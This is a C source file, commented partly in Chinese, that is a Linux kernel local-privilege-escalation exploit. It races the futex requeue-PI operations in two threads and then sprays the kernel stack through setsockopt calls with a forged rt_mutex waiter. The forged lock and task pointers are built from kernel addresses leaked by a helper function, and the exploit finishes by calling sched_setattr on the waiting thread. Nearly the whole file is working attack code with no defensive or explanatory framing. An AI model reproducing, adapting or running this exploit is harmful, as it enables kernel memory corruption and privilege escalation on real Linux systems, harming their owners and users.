/* v4_stamp.c — IPv4 setsockopt 栈喷溅写 W（Y76s）
 * do_ip_setsockopt: copy at sp+0x20, len 0x108
 * sp = 0x3c10 ⇒ base = 0x3c30；W = 0x3ce0 ⇒ 偏移 0xb0
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <stdint.h>
#include <stdlib.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <netinet/in.h>
#include <linux/futex.h>
#include <time.h>

#define NFDS 320
#define STAMP_LEN 0x104
#define OFF_W0   0xb0   /* W+0x00 = base + 0xb0 */
#define OFF_TASK 0xe0   /* W+0x30 */
#define OFF_LOCK 0xe8   /* W+0x38 */
#define OFF_PRIO 0xf0   /* W+0x40 */

static volatile uint32_t *f_t,*f_w,*f_c;
static volatile int w_ready,o_start,w_wait,done,w_tid,forged;
static int sock4=-1;
static uint64_t fake_lock_v, fake_w0_v;

static long fop(volatile uint32_t*u,int op,uint32_t v,void*t,void*u2,uint32_t v3){return syscall(SYS_futex,u,op,v,t,u2,v3);}
struct sa{uint32_t size,policy;uint64_t flags;int32_t nice;uint32_t prio;uint64_t r,d,p;};

static void stamp(void){
  unsigned char buf[STAMP_LEN]; memset(buf,0,sizeof buf);
  *(uint64_t*)(buf+OFF_W0)   = fake_w0_v;    /* tree_entry.__rb_parent_color */
  *(uint64_t*)(buf+OFF_TASK) = fake_w0_v;    /* task */
  *(uint64_t*)(buf+OFF_LOCK) = fake_lock_v;  /* lock ★ */
  *(uint64_t*)(buf+OFF_PRIO) = 120;          /* prio */
  for (int i=0;i<8;i++) setsockopt(sock4, IPPROTO_IP, MCAST_JOIN_SOURCE_GROUP, buf, sizeof buf);
}
static void *wt(void*x){(void)x;
  w_tid=gettid(); fop(f_c,FUTEX_LOCK_PI,0,NULL,NULL,0); w_ready=1;
  while(!o_start)usleep(1000);
  struct timespec ts; clock_gettime(CLOCK_MONOTONIC,&ts); ts.tv_sec+=3;
  w_wait=1; fop(f_w,FUTEX_WAIT_REQUEUE_PI,0,&ts,(void*)f_t,0);
  printf("W: futex returned\n");fflush(stdout);
  while(!done){for(volatile int i=0;i<20000;i++);}
  stamp(); forged=1;
  while(1){for(volatile int i=0;i<20000;i++);}
  return NULL;}
static void *ot(void*x){(void)x;
  fop(f_t,FUTEX_LOCK_PI,0,NULL,NULL,0); while(!w_ready)usleep(1000);
  o_start=1; fop(f_c,FUTEX_LOCK_PI,0,NULL,NULL,0); return NULL;}
int main(int argc, char**argv){
  setvbuf(stdout,NULL,_IONBF,0);
  sock4=socket(AF_INET,SOCK_DGRAM,0);
  if(sock4<0){perror("socket4");return 1;}
  printf("VER:V4 sock4=%d\n",sock4); fflush(stdout);
  size_t mm=(size_t)-1;
  extern size_t kernelsnitch_param(size_t,size_t,size_t,size_t,size_t,size_t);
  for(int a=0;a<8;a++){size_t c=kernelsnitch_param(0x380,3,(size_t)(sysconf(_SC_NPROCESSORS_ONLN)*2),4,0,0);
    printf("KS[%d] mm=0x%zx\n",a,c); if(c!=(size_t)-1 && ((c&0x7fff)%0x380)==0){mm=c;break;}}
  if(mm==(size_t)-1){printf("no mm\n");return 1;}
  uint64_t base=((uint64_t)mm)&~0x7fffULL;
  fake_lock_v=base+0x1350; fake_w0_v=base+0x2220;
  printf("base=0x%llx lock=0x%llx w0=0x%llx\n",(unsigned long long)base,(unsigned long long)fake_lock_v,(unsigned long long)fake_w0_v); fflush(stdout);
  /* 简单喷溅：socketpair + skb（复用之前思路，此处略） */
  f_t=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_w=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  f_c=mmap(NULL,4096,PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS,-1,0);
  *f_t=0;*f_w=0;*f_c=0;
  pthread_t a,b; pthread_create(&a,NULL,wt,NULL); pthread_create(&b,NULL,ot,NULL);
  while(!w_wait||!o_start)usleep(1000);
  usleep(100000);
  long r=fop(f_w,FUTEX_CMP_REQUEUE_PI,1,(void*)1,(void*)f_t,0);
  printf("REQUEUE ret=%ld errno=%d\n",r,errno); fflush(stdout);
  done=1;
  {int w=0;while(!forged&&w<6000){usleep(1000);w++;}}
  printf("forged=%d\n",forged); fflush(stdout);
  usleep(300000);
  struct sa at;
  for(int i=0;i<3;i++){memset(&at,0,sizeof at);at.size=sizeof at;at.policy=SCHED_BATCH;
    at.nice=(i%2)?-5:5;errno=0;long sr=syscall(SYS_sched_setattr,w_tid,&at,0);
    printf("sched_setattr[%d] ret=%ld errno=%d\n",i,sr,errno); fflush(stdout);}
  printf("SURVIVED\n"); fflush(stdout); sleep(2); return 0;}
